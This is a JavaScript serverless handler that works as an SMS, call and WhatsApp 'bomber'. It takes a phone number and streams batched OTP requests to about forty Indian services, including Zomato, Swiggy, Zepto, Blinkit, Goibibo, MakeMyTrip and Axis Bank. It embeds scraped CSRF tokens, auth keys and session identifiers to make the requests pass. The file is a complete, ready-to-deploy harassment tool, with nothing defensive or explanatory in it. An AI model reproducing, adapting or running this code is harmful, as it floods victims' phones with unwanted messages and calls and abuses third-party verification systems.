const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const BATCH_SIZE = 5;
const BATCH_DELAY_MS = 2000;

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const URLENC = { "Content-Type": "application/x-www-form-urlencoded" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [
    a("Zomato","SMS","https://accounts.zomato.com/login/phone","POST",{"content-type":"multipart/form-data; boundary=----WebKitFormBoundaryemaTKzi9XxpiQ5xs"},`$------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="country_id"\r\n\r\n1\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="number"\r\n\r\n9585236478\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="type"\r\n\r\ninitiate\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="hash"\r\n\r\n\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="id_token"\r\n\r\n\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="fb_token"\r\n\r\n\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="email"\r\n\r\n\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="name"\r\n\r\n\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="otp"\r\n\r\n\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="csrf_token"\r\n\r\n714f88e39dd6a99a66990ac09c819a69\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="lc"\r\n\r\n67fee86a6c054cf6a29819000f4890b6\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="verification_type"\r\n\r\nsms\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="message_uuid"\r\n\r\n\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs\r\nContent-Disposition: form-data; name="theme"\r\n\r\n\r\n------WebKitFormBoundaryemaTKzi9XxpiQ5xs--\r\n`),
    a("Housing.com","SMS","https://mightyzeus-mum.housing.com/api/gql?apiName=LOGIN_SEND_OTP_API&emittedFrom=client_buy_home&isBot=false&platform=mobile&source=mobile&source_name=AudienceWeb","POST",{"app-name":"mobile_web_buyer","content-type":"application/json; charset=UTF-8","phoenix-api-name":"LOGIN_SEND_OTP_API"},J({"query":"\n mutation(\n $email: String\n $phone: String\n $otpLength: Int\n $userAgent: String\n $method: String\n $preference: String\n $channel: String\n $country: String\n ) {\n sendOtp(\n phone: $phone\n email: $email\n otpLength: $otpLength\n userAgent: $userAgent\n method: $method\n preference: $preference\n channel: $channel\n country: $country\n ) {\n success\n message\n }\n }\n","variables":{"phone":"${n}","userAgent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36","otpLength":4}})),
    a("Confirm ticket","SMS",`https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber=${n}&newOtp=true&retry=false&channel=web&domainName=www.confirmtkt.com&testparamsp=true`,"GET",{"channel":"mweb","content-type":"application/json"},{}),
    a("Vyapaar","SMS","https://vyaparapp.in/check/user","POST",{"content-type":"application/x-www-form-urlencoded; charset=UTF-8","sec-ch-ua-arch":"\"\"","sec-ch-ua-bitness":"\"\"","sec-ch-ua-platform-version":"\"13.0.0\"","sec-ch-ua-wow64":"?0","x-requested-with":"XMLHttpRequest"},`_token=ZTIyr5jKqMnCXrUEmYDvi3f2hr9p51PiuiB5aMCB&country_code=91&remaining_trial_period=0&phone=${n}&firebase_otp=&email=`),
    a("Blinkit","SMS","https://blinkit.com/v2/accounts/","POST",{"app_client":"consumer_web","app_version":"52434332","auth_key":"c761ec3633c22afad934fb17a66385c1c06c5472b4898b866b7306186d0bb477","content-type":"application/x-www-form-urlencoded","device_id":"df46f0189de36dfa","lat":"28.4465616","lon":"77.040489","platform":"mobile_web","rn_bundle_version":"1009003012","sec-ch-ua-arch":"\"\"","sec-ch-ua-bitness":"\"\"","sec-ch-ua-full-version":"\"137.0.7337.0\"","sec-ch-ua-full-version-list":"\"Chromium\";v=\"137.0.7337.0\", \"Not/A)Brand\";v=\"24.0.0.0\"","sec-ch-ua-model":"\"V2050\"","sec-ch-ua-platform-version":"\"13.0.0\"","session_uuid":"f8c5b25a-745d-41cc-ab9c-9f2cf173a3ca","web_app_version":"1008010016"},`user_phone=${n}`),
    a("Fundsbull","SMS","https://backend.fundsbull.com/api/user/send-otp","POST",{"content-type":"application/json"},J({"phone_number":"${n}"})),
    a("Zeptp","SMS","https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/","POST",{"access-control-allow-credentials":"true","access-control-allow-methods":"GET, POST, OPTIONS","access-control-allow-origin":"*","app_sub_platform":"WEB","app_version":"18.2.11","appversion":"18.2.11","auth_from_cookie":"true","auth_revamp_flow":"v2","bundleversion":"v1","compatible_components":",NEW_BILL_INFO,RE_PROMISE_ETA_ORDER_SCREEN_ENABLED,SUPERSTORE_V1,MANUALLY_APPLIED_DELIVERY_FEE_RECEIVABLE,MARKETPLACE_REPLACEMENT,ZEPTO_PASS:5,CART_REDESIGN_ENABLED,SHIPMENT_WIDGETIZATION_ENABLED,TABBED_CAROUSEL_V2,24X7_ENABLED_V1,PROMO_CASH:0,HOMEPAGE_V2,SUPER_SAVER:1,NO_PLATFORM_CHECK_ENABLED_V2,HP_V4_FEED,GIFT_CARD,SCLP_ADD_MONEY,GIFTING_ENABLED,OFSE,WIDGET_BASED_ETA,PC_REVAMP_1,NEW_ETA_BANNER,NO_COST_EMI_V1,ITEMISATION_ENABLED,SWAP_AND_SAVE_ON_CART,WIDGET_RESTRUCTURE,PRICING_CAMPAIGN_ID,BACHAT_FOR_ALL,TABBED_CAROUSEL_V3,MULTITAB_V2,VERTICAL_FEED_PRODUCT_GRID,CART_LMS:2,SAMPLING_UPSELL_CAMPAIGN,DISCOUNTED_ADDONS_ENABLED,UPSELL_COUPON_SS:0,SIZE_EXCHANGE_ENABLED,ENABLE_FLOATING_CART_BUTTON,SAMPLING_V3,HYBRID_CAMPAIGN,","content-type":"application/json; charset=UTF-8","device_id":"6bca106a-9c8c-42f0-993d-095cad04cebf","deviceid":"6bca106a-9c8c-42f0-993d-095cad04cebf","marketplace_type":"SUPER_SAVER","platform":"WEB","request-signature":"b1f37f99ed091182011797ce5e041e28cdd87d7676ecc9582d81a2f64f3bf5aa","request_id":"d702987f-6b64-4762-b3fb-1fab25b00f9a","requestid":"d702987f-6b64-4762-b3fb-1fab25b00f9a","session_id":"c04d010e-0fcc-4998-8316-fd922a73db9e","sessionid":"c04d010e-0fcc-4998-8316-fd922a73db9e","source":"DIRECT","store_etas":"{\"b4dc8d65-ed2e-4142-81b6-373982b13500\":-1,\"0059ff6a-7eb0-477a-a7f5-69256f2c444b\":-1}","store_id":"b4dc8d65-ed2e-4142-81b6-373982b13500","store_ids":"b4dc8d65-ed2e-4142-81b6-373982b13500,0059ff6a-7eb0-477a-a7f5-69256f2c444b","storeid":"b4dc8d65-ed2e-4142-81b6-373982b13500","tenant":"ZEPTO","x-csrf-secret":"wcAMGDXqQ_o","x-requested-with":"XMLHttpRequest","x-timezone":"e41b039d5f68a97f13a7f759606bed53ab595e9b466cf61357dd1e05ca8b5ae9","x-widget-id":"019f0925-0b55-7bed-8633-b0aa475bbf5a","x-xsrf-token":"bjteBtsFdsKwk5X_ACpl7:9HSyxV8jx81meeoUyVNKEbAtb4E.0P8HR+SKVptimiC2vtgCTe1nDUTEo/ZVtIJ3RtFPH3Q"},J({"mobileNumber":"${n}","countryCode":"+91"})),
    a("Swiggy SMS","SMS","https://www.swiggy.com/mapi/auth/sms-otp","POST",{"__fetch_req__":"true","content-type":"application/json","platform":"mweb","user-id":"0"},J({"mobile":"${n}","_csrf":"notKojvwkyrA-uduqKILad_94LiPqLg9mPIckXUU"})),
    a("Aksh digital","SMS","https://cms-digital.aakash.ac.in/cms/external/otp","POST",{"content-type":"application/json"},J({"mobile_number":"${n}","source":"ADW_LOGIN","referer":"https://aakashdigital.com/","web_request_id":"fb079e8a7bcb2fed4c0344532717bf9d"})),
    a("StudyPanda SMS","SMS","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"1"})),
    a("StudyPanda WA","WhatsApp","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"2"})),
    a("StudyPanda SciFun","SMS",`https://studypanda.live/api/scienceandfun/login?phone=${n}`,"GET",{}),
    a("StudyPanda Vibrant","SMS",`https://studypanda.live/api/vibrant/login?phone=${n}`,"GET",{}),
    a("Flipkart Pixel","SMS",`https://img1a.flixcart.com/batman-returns/batman-returns/p/images/logo_lite-cbb357.png`,"GET",{Host:"img1a.flixcart.com",Connection:"keep-alive","User-Agent":UO,Accept:"*/*",Referer:`https://www.flipkart.com/login/verify?type=mobile&verificationType=otp&loginIdentifier=${n}`,"Accept-Encoding":"gzip, deflate"}),
    a("GoKwik","SMS","https://gkx.gokwik.co/v3/gkstrict/auth/otp/send","POST",F,J({phone:n,country:"in"})),
    a("Hungama","SMS","https://communication.api.hungama.com/v1/communication/otp","POST",F,J({mobileNo:n,countryCode:"+91",appCode:"un",messageId:"1",device:"web"})),
    a("Smytten","SMS","https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode","POST",F,J({phone:n,email:"test@example.com"})),
    a("Animall","SMS","https://animall.in/zap/auth/login","POST",F,J({phone:n,signupPlatform:"NATIVE_ANDROID"})),
    a("InstaCash","SMS","https://getinstacash.in/sell/getData.php","POST",{Host:"getinstacash.in",Accept:"*/*","X-Requested-With":"XMLHttpRequest","User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8",Origin:"https://getinstacash.in",Referer:"https://getinstacash.in/sell/login"},`type=sendOTP&mobile=${n}`),
    a("FreeFire Bomber","SMS",`https://freefire-api.ct.ws/bomber4.php?phone=${n}&duration=10`,"GET",{"User-Agent":"Mozilla/5.0"}),
    a("KPN Fresh","SMS","https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB","POST",F,J({phone_number:{number:n,country_code:"+91"}})),
    a("Zomato","SMS","https://www.zomato.com/php/asyncLogin.php","POST",URLENC,`phone=${n}`),
    a("Airtel Thanks","SMS","https://www.airtel.in/thanks-app/otp","POST",F,J({mobile:n})),
    a("Byjus","SMS","https://byjus.com/api/otp/send","POST",F,J({phone:n})),
    a("Pristyn Care","SMS","https://www.pristyncare.com/api/otp","POST",F,J({mobile:n})),
    a("Housing.com","WhatsApp","https://mightyzeus-mum.housing.com/api/gql?apiName=LOGIN_SEND_OTP_API&emittedFrom=client_buy_home&isBot=false&platform=mobile&source=mobile&source_name=AudienceWeb","POST",{"app-name":"mobile_web_buyer","content-type":"application/json; charset=UTF-8","phoenix-api-name":"LOGIN_SEND_OTP_API"},J({"query":"\n mutation(\n $email: String\n $phone: String\n $otpLength: Int\n $userAgent: String\n $method: String\n $preference: String\n $channel: String\n $country: String\n ) {\n sendOtp(\n phone: $phone\n email: $email\n otpLength: $otpLength\n userAgent: $userAgent\n method: $method\n preference: $preference\n channel: $channel\n country: $country\n ) {\n success\n message\n }\n }\n","variables":{"phone":"${n}","userAgent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36","otpLength":4,"preference":"whatsapp"}})),
    a("Axis Bank","SMS","https://www.axisbank.com/api/otp","POST",F,J({phone:n})),
    a("Goibibo SMS","SMS","https://goibibo.com/api/v2/login/sendotp","POST",F,J({number:n,otpOnCall:true})),
    a("Goibibo SMS 2","SMS","https://goibibo.com/gw/login-register/v1/sendOTP","POST",F,J({mobileNumber:n})),
    a("Goibibo Call","Call","https://goibibo.com/api/v1/customers/sendOtp","POST",F,J({mobileNumber:n})),
    a("Goibibo SMS 3","SMS","https://goibibo.com/api/v2/otpgenerate","POST",F,J({phone:n,countryCode:"91"})),
    a("Goibibo SMS 4","SMS","https://goibibo.com/v3/auth/otp","POST",F,J({number:n,otpOnCall:true})),
    a("Makemytrip SMS 2","SMS","https://makemytrip.com/v1/user/otplogin","POST",F,J({phone:n,countryCode:"91"})),
    a("Goibibo SMS 7","SMS","https://goibibo.com/api/v2/auth/send-otp","POST",F,J({phoneNumber:n,otpType:"voice"})),
    a("Goibibo WA 2","WhatsApp","https://goibibo.com/v1/user/otplogin","POST",F,J({phoneNumber:n,otpType:"voice"})),
    a("Goibibo Call 4","Call","https://goibibo.com/api/v1/customers/sendOtp","POST",F,J({phoneNumber:n,otpType:"voice"})),
    a("Swiggy 2 SMS","SMS","https://www.swiggy.com/mapi/auth/sms-otp","POST",{"__fetch_req__":"true","content-type":"application/json","platform":"mweb","user-id":"0"},J({"mobile":"${n}","_csrf":"notKojvwkyrA-uduqKILad_94LiPqLg9mPIckXUU"})),
    a("Goibibo Call 5","Call","https://goibibo.com/api/v2/login/sendotp","POST",F,J({number:n,otpOnCall:true})),
    a("Makemytrip Call 5","Call","https://makemytrip.com/gw/login-register/v1/sendOTP","POST",F,J({mobile:n})),
    a("Goibibo SMS 8","SMS","https://goibibo.com/gw/login-register/v1/sendOTP","POST",F,J({phoneNumber:n,otpType:"voice"})),
    a("Makemytrip Call 6","Call","https://makemytrip.com/v3/auth/otp","POST",F,J({number:n,otpOnCall:true}))
  ];
}

function splitUrl(fullUrl) {
  try {
    const u = new URL(fullUrl);
    return { base: `${u.protocol}//${u.host}`, endpoint: u.pathname + (u.search || "") };
  } catch {
    return { base: fullUrl, endpoint: "" };
  }
}

async function call(cfg) {
  const t0 = Date.now();
  const opts = { method: cfg.method || "GET", headers: cfg.headers || {}, signal: AbortSignal.timeout(T) };
  if (cfg.body !== undefined && cfg.method !== "GET" && cfg.method !== "HEAD") opts.body = cfg.body;
  const r = await fetch(cfg.url, opts);
  const ms = Date.now() - t0;
  const txt = await r.text();
  if (!r.ok) {
    const e = new Error(`HTTP ${r.status}`);
    e.httpStatus = r.status;
    e.durationMs = ms;
    throw e;
  }
  return { httpStatus: r.status, durationMs: ms };
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

export const onRequest = async ({ request }) => {
  if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

  const url = new URL(request.url);
  const raw = (url.searchParams.get("num") || url.searchParams.get("phone") || "").trim();
  if (!raw) return new Response("Missing ?num=<number>", { status: 400, headers: CORS });
  const num = raw.replace(/[\s()-]/g, "");
  if (!/^\+?\d{7,15}$/.test(num)) return new Response("Invalid phone number", { status: 400, headers: CORS });

  const apis = targets(num);
  const encoder = new TextEncoder();
  const t0 = Date.now();

  const stream = new ReadableStream({
    async start(controller) {
      const send = (obj) => controller.enqueue(encoder.encode(`data: ${JSON.stringify(obj)}\n\n`));

      send({ event: "start", total: apis.length });

      const succeeded = [];
      const failed = [];

      for (let i = 0; i < apis.length; i += BATCH_SIZE) {
        const batch = apis.slice(i, i + BATCH_SIZE);
        send({ event: "batch_start", batchIndex: Math.floor(i / BATCH_SIZE) + 1, count: batch.length });

        const settled = await Promise.allSettled(batch.map(call));

        settled.forEach((o, j) => {
          const cfg = batch[j];
          const { base, endpoint } = splitUrl(cfg.url);
          if (o.status === "fulfilled") {
            const entry = {
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
              httpStatus: o.value.httpStatus, durationMs: o.value.durationMs,
            };
            succeeded.push(entry);
            send({ event: "result", status: "success", ...entry });
          } else {
            const r = o.reason;
            const isT = r?.name === "TimeoutError" || r?.name === "AbortError";
            const entry = {
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
              httpStatus: r?.httpStatus ?? null,
              error: isT ? `Timeout ${T}ms` : (r?.message || "Unknown"),
            };
            failed.push(entry);
            send({ event: "result", status: "failed", ...entry });
          }
        });

        const isLast = i + BATCH_SIZE >= apis.length;
        if (!isLast) {
          send({ event: "cooldown", nextInMs: BATCH_DELAY_MS });
          await sleep(BATCH_DELAY_MS);
        }
      }

      send({
        event: "done",
        summary: {
          total: apis.length,
          fulfilled: succeeded.length,
          rejected: failed.length,
          totalDurationMs: Date.now() - t0,
        },
      });
      controller.close();
    },
  });

  return new Response(stream, {
    headers: {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      "Connection": "keep-alive",
      ...CORS,
    },
  });
};
